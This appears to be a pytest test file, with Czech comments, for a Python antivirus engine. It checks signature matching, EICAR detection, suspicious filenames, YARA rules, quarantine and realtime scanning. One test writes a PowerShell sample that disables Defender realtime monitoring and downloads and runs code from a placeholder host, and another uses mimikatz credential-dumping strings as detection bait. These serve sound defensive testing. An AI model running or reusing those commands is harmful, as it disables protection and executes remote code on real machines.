import hashlib
import os
import zipfile

import pytest

# Testovací řetězec EICAR, složený z částí, aby zdrojový kód sám nespouštěl poplach.
# Neškodný „falešný malware“ – jeho otisk se v testech přidá do databáze.
FAKE = b"antivir-test-sample: tento soubor neni skodlivy"
EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-" + "TEST-FILE!$H+H*").encode()


@pytest.fixture()
def engine(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTIVIR_HOME", str(tmp_path / "home"))
    from antivir.config import Settings
    from antivir.engine import Engine

    settings = Settings(tmp_path / "home" / "settings.json")
    settings.set("watch_folders", [])
    eng = Engine(settings)
    eng.sigdb.add_many([(hashlib.sha256(FAKE).hexdigest(), "Test.FakeMalware")])
    return eng


def test_eicar_hash_matches_builtin():
    from antivir.signatures import EICAR_SHA256

    assert hashlib.sha256(EICAR).hexdigest() == EICAR_SHA256


def test_detects_eicar(engine, tmp_path):
    f = tmp_path / "eicar.com"
    try:
        f.write_bytes(EICAR)
        r = engine.scanner.scan_file(str(f))
    except OSError:
        pytest.skip("testovací soubor zablokoval jiný antivirus")
    if r.verdict == "error":
        pytest.skip("testovací soubor zablokoval jiný antivirus")
    assert r.verdict == "malware"
    assert "EICAR" in r.description


def test_clean_file(engine, tmp_path):
    f = tmp_path / "hello.txt"
    f.write_text("ahoj světe", encoding="utf-8")
    assert engine.scanner.scan_file(str(f)).verdict == "clean"


def test_malware_inside_zip(engine, tmp_path):
    z = tmp_path / "balik.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("readme.txt", "nic")
        zf.writestr("slozka/vzorek.com", FAKE)
    r = engine.scanner.scan_file(str(z))
    assert r.verdict == "malware"
    assert "vzorek.com" in r.description


def test_double_extension(engine, tmp_path):
    f = tmp_path / "faktura.pdf.exe"
    f.write_bytes(b"MZ" + b"\0" * 100)
    r = engine.scanner.scan_file(str(f))
    assert r.verdict == "suspicious"


def test_rtlo_name(engine, tmp_path):
    f = tmp_path / "foto\u202egpj.exe"
    f.write_bytes(b"MZ")
    assert engine.scanner.scan_file(str(f)).verdict == "suspicious"


def test_suspicious_powershell(engine, tmp_path):
    f = tmp_path / "skript.ps1"
    f.write_text(
        "Set-MpPreference -DisableRealtimeMonitoring $true\n"
        "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\n"
        , encoding="utf-8",
    )
    r = engine.scanner.scan_file(str(f))
    assert r.verdict == "suspicious"


def test_benign_powershell(engine, tmp_path):
    f = tmp_path / "zaloha.ps1"
    f.write_text("Get-ChildItem C:\\Data | Copy-Item -Destination D:\\Zaloha -Recurse\n", encoding="utf-8")
    assert engine.scanner.scan_file(str(f)).verdict == "clean"


def test_yara_rule(engine, tmp_path):
    if not engine.yara.available:
        pytest.skip("yara-python není nainstalován")
    f = tmp_path / "nastroj.bin"
    f.write_bytes(b"xx mimikatz yy sekurlsa::logonpasswords zz gentilkiwi")
    r = engine.scanner.scan_file(str(f))
    assert r.verdict == "malware"
    assert any(x.engine == "yara" for x in r.findings)


def test_scan_paths_and_exclusions(engine, tmp_path):
    d = tmp_path / "data"
    (d / "sub").mkdir(parents=True)
    (d / "sub" / "vzorek.com").write_bytes(FAKE)
    (d / "ok.exe").write_bytes(b"MZ" + b"\0" * 10)
    (d / "foto.jpg").write_bytes(b"\xff\xd8\xff")
    summary = engine.scanner.scan_paths([str(d)])
    assert summary.files_scanned == 2  # .jpg se v rychlém režimu přeskočí
    assert len(summary.threats) == 1

    engine.settings.set("exclusions", [str(d / "sub")])
    assert len(engine.scanner.scan_paths([str(d)]).threats) == 0


def test_quarantine_roundtrip(engine, tmp_path):
    f = tmp_path / "vzorek.com"
    f.write_bytes(FAKE)
    item = engine.quarantine.add(str(f), "test")
    assert not f.exists()
    blob = engine.quarantine.dir / f"{item}.bin"
    assert blob.read_bytes() != FAKE  # uložený obsah je zakódovaný
    assert engine.scanner.scan_file(str(blob)).verdict == "clean"
    assert len(engine.quarantine.list()) == 1
    restored = engine.quarantine.restore(item)
    assert open(restored, "rb").read() == FAKE
    assert engine.quarantine.list() == []


def test_realtime_check_quarantines(engine, tmp_path):
    f = tmp_path / "stazeno.com"
    f.write_bytes(FAKE)
    ev = engine.realtime.check_now(str(f))
    assert ev is not None and ev.action == "quarantined"
    assert not f.exists()


def test_realtime_watcher(engine, tmp_path):
    import time

    watched = tmp_path / "Downloads"
    watched.mkdir()
    events = []
    engine.realtime.on_event = events.append
    engine.realtime.start([str(watched)])
    try:
        (watched / "virus.com").write_bytes(FAKE)
        deadline = time.time() + 15
        while not events and time.time() < deadline:
            time.sleep(0.2)
    finally:
        engine.realtime.stop()
    assert events and events[0].action == "quarantined"
    assert not (watched / "virus.com").exists()


def test_bazaar_csv_parser():
    from antivir.updater import parse_bazaar_csv

    sha = "a" * 64
    lines = [
        "################\n",
        "# MalwareBazaar\n",
        f'"2025-01-01 00:00:00", "{sha}", "{"b" * 32}", "{"c" * 40}", "rep", "x.exe", "exe", '
        '"application/x-dosexec", "AgentTesla", "n/a", "n/a", "n/a", "n/a", "n/a"\n',
        f'"2025-01-01 00:00:00", "{"d" * 64}", "x", "y", "rep", "y.doc", "doc", "m", "n/a"\n',
        "nesmysl\n",
    ]
    out = list(parse_bazaar_csv(iter(lines)))
    assert out[0] == (sha, "AgentTesla [MalwareBazaar]")
    assert out[1][0] == "d" * 64 and "doc" in out[1][1]
    assert len(out) == 2


def test_signature_import(engine):
    added = engine.sigdb.add_many([("f" * 64, "Test"), ("f" * 64, "Dup"), ("zz", "bad")])
    assert added == 1
    assert engine.sigdb.lookup("f" * 64) == "Test"


def test_cli_scan(engine, tmp_path, capsys):
    from antivir.cli import main

    f = tmp_path / "vzorek.com"
    f.write_bytes(FAKE)
    assert main(["scan", str(f), "--quarantine"]) == 1
    out = capsys.readouterr().out
    assert "Škodlivý" in out and "Test.FakeMalware" in out
    assert not f.exists()
